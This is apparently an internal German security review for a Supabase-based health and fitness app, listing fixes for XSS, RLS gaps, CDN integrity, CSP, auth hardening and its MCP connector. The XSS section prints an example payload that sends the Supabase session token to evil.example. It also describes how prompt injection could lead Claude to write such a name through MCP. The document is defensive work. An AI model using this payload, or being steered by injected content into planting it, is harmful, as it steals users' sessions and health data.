# 01 · Security

> Ziel: Kein Nutzer kann je Daten eines anderen sehen oder ändern, keine fremde Seite kann im Namen eines Nutzers handeln, und ein Fehler in einer Abhängigkeit reißt nicht die ganze App mit.

DSCPLN speichert Trainings-, Körper- und Ernährungsdaten, also Gesundheitsdaten. Ein Leak wäre nicht nur peinlich, sondern ein meldepflichtiger Datenschutzvorfall (siehe [02-datenschutz-dsgvo.md](02-datenschutz-dsgvo.md)).

## Was schon gut ist

- **Row Level Security auf allen Tabellen** in `supabase/schema.sql`, jeweils mit `using` *und* `with check` auf `auth.uid()`.
- **Kein Service-Role-Key im Client.** `js/config.js` enthält nur den öffentlichen Anon-Key; das ist bei Supabase so vorgesehen, die Sicherheit kommt von RLS.
- **MCP-Connector nutzt das OAuth-Token des Nutzers**, nicht den Service-Role-Key. RLS greift also auch für Claude. Schreib-Tools löschen nie.
- **Supabase-JS ist auf eine Version gepinnt** (`@supabase/supabase-js@2.110.6`).
- **Fehler-Popups nur im Debug-Modus** (`?debug=1`), Endnutzer sehen keine Stacktraces.

## Was fehlt (nach Dringlichkeit)

### ✅ 1. Stored XSS durch `innerHTML` mit Nutzertexten

> **Erledigt** in PR #59 (v5.45): `js/escape.js` mit `esc()`/`jsArg()`, Regel in `CLAUDE.md`.

Im Code gibt es ~190 `innerHTML`-Zuweisungen und keinen Escape-Helfer. Beispiele:

```js
// js/exercises.js:72
`<div class="exercise-name">${e.name}</div>`
```

Ein Übungsname wie `<img src=x onerror="fetch('https://evil.example/?t='+localStorage.getItem('sb-…'))">` würde Code ausführen und könnte das Supabase-Session-Token aus `localStorage` stehlen. Besonders relevant, weil **Claude über MCP Namen schreiben kann**: Eine Prompt-Injection (z. B. aus einer Webseite, die Claude gelesen hat) könnte so einen Namen anlegen.

**Fix:**
1. Einen zentralen Helfer einführen, z. B. in `js/ui.js`:
   ```js
   function esc(s) {
     return String(s ?? '').replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
   }
   ```
2. Jede Interpolation von Nutzerdaten (Namen, Notizen, Kategorien, Supplements, Lebensmittel aus Open Food Facts!) in Template-Strings durch `${esc(x)}` ersetzen. Wo möglich lieber `textContent` verwenden.
3. Zusätzlich serverseitig im MCP-Server Namen validieren (Länge, keine `<>`), als zweite Verteidigungslinie.
4. Danach eine **Content-Security-Policy** setzen (siehe unten), die Inline-Event-Handler blockt.

### ✅ 2. `profiles.subscription_tier` ist vom Nutzer selbst änderbar

> **Erledigt** in PR #60, in Prod angewendet (Trigger `protect_subscription_tier`).

Die Policy auf `profiles` erlaubt `for all` mit `auth.uid() = id`. Damit kann jeder eingeloggte Nutzer per REST `subscription_tier = 'pro'` setzen. Heute egal, sobald es Bezahlfunktionen gibt aber eine Lücke.

**Fix:** Abrechnungsrelevante Felder in eine eigene Tabelle (z. B. `entitlements`) mit nur `select`-Policy für Nutzer; Schreiben nur per Service-Role aus einem Webhook (Stripe / App-Store-Server-Notifications). Alternativ Column-Level-Privileges: `revoke update (subscription_tier) on profiles from authenticated;`.

### ✅ 3. `security definer`-Funktion ohne festen `search_path`

> **Erledigt** in PR #60 (`search_path = ''`). Zusätzlich PR #67: Trigger-Funktionen sind nicht mehr per RPC aufrufbar (`revoke execute`), in Prod angewendet; Security-Advisor-Warnungen 0028/0029 sind weg.

`public.handle_new_user()` läuft mit Owner-Rechten, aber ohne `set search_path`. Der Supabase Security Advisor meldet das.

```sql
create or replace function public.handle_new_user()
returns trigger
language plpgsql
security definer
set search_path = ''
as $$
begin
  insert into public.profiles (id, subscription_tier) values (new.id, 'free');
  return new;
end;
$$;
```

### 🟠 4. Drittanbieter-Skripte ohne Integritätsprüfung

`canvas-confetti` (jsDelivr), `html5-qrcode` (unpkg), `supabase-js` (jsDelivr) und Google Fonts werden live von CDNs geladen. Wird ein CDN oder Paket kompromittiert, läuft fremder Code mit vollem Zugriff auf die Session.

**Fix (bevorzugt):** Dateien ins Repo legen (`vendor/`), in `sw.js` cachen, Version im Dateinamen. Das hilft auch Offline-Betrieb und DSGVO (Google Fonts, siehe 02).
**Fix (Minimum):** `integrity="sha384-…" crossorigin="anonymous"` an jedes externe `<script>`.

### 🟠 5. Keine Content-Security-Policy

GitHub Pages kann keine HTTP-Header setzen, aber ein `<meta http-equiv="Content-Security-Policy">` funktioniert. Erst sinnvoll, wenn Inline-Handler (`onclick="…"`) und Inline-Skripte reduziert sind. Zielbild:

```
default-src 'self';
script-src 'self';
style-src 'self' 'unsafe-inline';
img-src 'self' data: blob: https://images.openfoodfacts.org;
connect-src 'self' https://<ref>.supabase.co wss://<ref>.supabase.co https://world.openfoodfacts.org;
font-src 'self';
frame-ancestors 'none';   (wirkt nur als Header, nicht als meta)
```

Schrittweise vorgehen: erst mit `Content-Security-Policy-Report-Only` testen (nur als Header möglich) oder lokal in Playwright prüfen, ob die Konsole Verstöße zeigt.

### 🟡 6. Auth-Härtung im Supabase-Dashboard

- **E-Mail-Bestätigung** an (ist es, laut Signup-Text).
- **Passwort-Mindestlänge ≥ 10** und „Leaked password protection" (HaveIBeenPwned) aktivieren. *(Leaked-Password-Schutz gibt es erst ab Supabase Pro; Stand 2026-12-09 meldet der Advisor ihn noch als aus.)*
- **Rate Limits** für Signup/Login/OTP prüfen; **CAPTCHA** (hCaptcha/Turnstile) vor dem öffentlichen Launch, sonst Spam-Accounts.
- **Redirect-URLs** auf exakt die eigenen Domains beschränken (keine Wildcards).
- **Eigener SMTP-Server** (z. B. Resend, Postmark): der eingebaute Supabase-Mailer ist stark limitiert und nicht für Produktion gedacht.
- Optional später: **MFA (TOTP)** anbieten.
- **Passwort-Reset** (seit PR #71): Die Reset-Seite muss exakt in den Redirect-URLs stehen. Die Antwort auf „Passwort vergessen“ darf nicht verraten, ob eine E-Mail registriert ist. Reset-Links sind kurzlebig und einmalig (Supabase-Standard nicht verlängern). Ohne eigenen SMTP kommen Reset-Mails wegen des Supabase-Limits (wenige Mails pro Stunde) eventuell nicht an. Nach einem Wechsel auf die eigene Domain alle URLs nachziehen.

### 🟡 7. MCP-/OAuth-Connector

- Dynamic Client Registration ist offen, d. h. jeder kann sich als Client registrieren. Das ist für Claude nötig und okay, **weil die Consent-Seite dem Nutzer klar zeigt, welcher Client Zugriff will**. Prüfen, dass `oauth/consent/` Client-Name *und* Redirect-Domain anzeigt, damit ein Fake-Client „DSCPLN Official" auffällt.
- `Access-Control-Allow-Origin: *` am MCP-Endpoint ist vertretbar, weil Bearer-Tokens (keine Cookies) verwendet werden. Nicht auf Cookie-Auth umstellen.
- Schreib-Tools: Eingaben strikt validieren (Längen, erlaubte Zeichen, Zahlenbereiche), Fehlermeldungen ohne interne Details.
- Rate Limit pro Nutzer überlegen (Edge Functions haben keines eingebaut), damit ein fehlerhafter Agent nicht tausende Zeilen anlegt.
- Bei jedem Redeploy Commit-Pin im Stub prüfen; Stub importiert Code von jsDelivr: **immer auf einen Commit-Hash pinnen, nie auf einen Branch.**

### 🟡 8. Altlasten entfernen

- [x] Edge Function `ai-proxy` und Secret `GEMINI_API_KEY` gelöscht (Jali, 2026-12-12).
- Tabelle `ai_chats`: wird sie noch gebraucht? Wenn nicht, Daten exportieren/löschen und Sync-Mapping entfernen (Datensparsamkeit).

## Secrets: Regeln

| Was | Wo | Darf ins Repo? |
|---|---|---|
| Supabase URL + Anon/Publishable Key | `js/config.js` | ✅ ja, öffentlich by design |
| Service-Role / Secret Key | nur Supabase-Secrets bzw. CI-Secrets | ❌ nie |
| DB-Passwort | Passwortmanager | ❌ nie |
| App-Store-/Play-Signing-Keys | Passwortmanager + Offline-Backup | ❌ nie |
| API-Keys Dritter (Mail, Sentry-DSN ist ok) | Supabase Edge Function Secrets | ❌ (DSN ✅) |

- **GitHub Secret Scanning + Push Protection** im Repo aktivieren (Settings → Code security). Kostenlos für öffentliche Repos.
- Wenn je ein Secret committet wurde: **sofort rotieren**, Löschen aus der Historie reicht nicht.

## Abhängigkeiten

- **Dependabot** aktivieren (auch ohne `package.json` sinnvoll für GitHub Actions). Für CDN-Skripte einmal pro Quartal Versionen und Advisories manuell prüfen.
- Neue Bibliothek nur, wenn sie wirklich nötig ist; jede ist Vertrauen in fremde Leute.

## Regelmäßige Checks

- **Supabase Security Advisor** (Dashboard → Advisors) vor jedem Release: muss leer sein oder jede Warnung begründet.
- **RLS-Test**: mit zwei Test-Accounts prüfen, dass A die Daten von B weder lesen noch schreiben kann (siehe [04-git-workflow-ci-tests.md](04-git-workflow-ci-tests.md)).
- **Neue Tabelle = RLS an + Policy im gleichen Migration-File.** Ohne Ausnahme.
- Vor dem Launch einen fremden Blick (Freund mit Security-Erfahrung, oder eine `security-review` mit Claude Code) auf Auth, RLS und MCP werfen lassen.

## Sicherheitslücken melden lassen

`SECURITY.md` im Repo und `/.well-known/security.txt` auf der Website anlegen, mit einer Kontaktadresse. Das ist Standard und signalisiert Seriosität.
